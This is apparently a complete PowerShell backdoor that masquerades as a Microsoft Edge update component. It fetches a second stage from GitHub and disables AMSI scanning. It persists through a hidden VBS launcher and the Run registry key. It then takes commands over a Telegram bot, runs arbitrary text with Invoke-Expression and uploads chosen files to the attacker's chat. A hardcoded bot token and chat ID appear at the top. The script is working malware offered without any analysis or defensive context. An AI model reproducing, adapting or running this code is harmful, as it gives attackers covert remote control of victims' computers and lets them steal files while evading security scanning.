$TOK  = '9181149742:AAH1St2BXhpRxURps_cwvKVWnoSz-_-g_Gc'
$CHAT = '8850750237'
$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate"
$self = "$dir\b.txt"
$vbs  = "$dir\upd.vbs"
$off  = "$dir\.o"
$SRC  = 'https://raw.githubusercontent.com/leorik13-booba/static/main/checkon.ps1'
$LOG  = "$env:TEMP\beacon.log"

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

function L($m) { "$(Get-Date -f HH:mm:ss) $m" | Add-Content $LOG }
L "arranque pid=$PID existe_self=$(Test-Path $self)"

$B = "`$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');`$a.GetField('amsiInitFailed','NonPublic,Static').SetValue(`$null,`$true);"

if (-not (Test-Path $self)) {
    try {
        New-Item -ItemType Directory -Force $dir | Out-Null
        $c = (New-Object Net.WebClient).DownloadString($SRC)
        L "descarga len=$($c.Length)"
        if (-not $c -or $c.Length -lt 200) { L 'descarga vacia'; return }
        if ($c -notmatch 'EdgeUpd9') { L "contenido no es checkon: $($c.Substring(0,60))"; return }
        $c | Set-Content $self -Encoding UTF8
        $tpl = 'CreateObject("WScript.Shell").Run "powershell -NoP -W Hidden -Ep Bypass -c ""{0}iex (gc ''{1}'' -Raw)""",0'
        Set-Content $vbs ($tpl -f $B, $self)
        New-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' `
            -Value "wscript.exe `"$vbs`"" -PropertyType String -Force | Out-Null
        Start-Process wscript.exe $vbs
        L 'instalado'
    } catch { L "ERROR install :: $_" }
    return
}

$mtx = New-Object Threading.Mutex($false, 'EdgeUpd9')
if (-not $mtx.WaitOne(0)) { L 'mutex ocupado, salgo'; exit }
L 'loop arriba'

function Reply([string]$t) {
    if (-not $t) { $t = 'ok' }
    if ($t.Length -gt 3500) { $t = $t.Substring(0, 3500) + "`n[...]" }
    Invoke-RestMethod "https://api.telegram.org/bot$TOK/sendMessage" -Method Post `
        -Body @{ chat_id = $CHAT; text = $t } -TimeoutSec 15 | Out-Null
}

while ($true) {
    $o = if (Test-Path $off) { [int](Get-Content $off) } else { 0 }
    try { $r = Invoke-RestMethod "https://api.telegram.org/bot$TOK/getUpdates?offset=$($o+1)&timeout=30" -TimeoutSec 45 }
    catch { Start-Sleep 15; continue }

    foreach ($u in $r.result) {
        $o = $u.update_id; $o | Set-Content $off
        if ($u.message.chat.id -ne $CHAT) { continue }
        $c = $u.message.text

        if ($c -eq 'die') {
            Reply 'chau'
            Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' -EA 0
            Remove-Item $vbs, $self, $off -Force -EA 0
            exit
        }
        if ($c -match '^sleep (\d+)') { Start-Sleep ([int]$matches[1]); Reply "dormi $($matches[1])s"; continue }
        if ($c -match '^up (.+)$') {
            curl.exe -s -F chat_id=$CHAT -F document=@"$($matches[1])" "https://api.telegram.org/bot$TOK/sendDocument" | Out-Null
            Reply 'enviado'
            continue
        }

        try { Reply ((Invoke-Expression $c 2>&1 | Out-String)) } catch { Reply "ERR: $_" }
    }
}
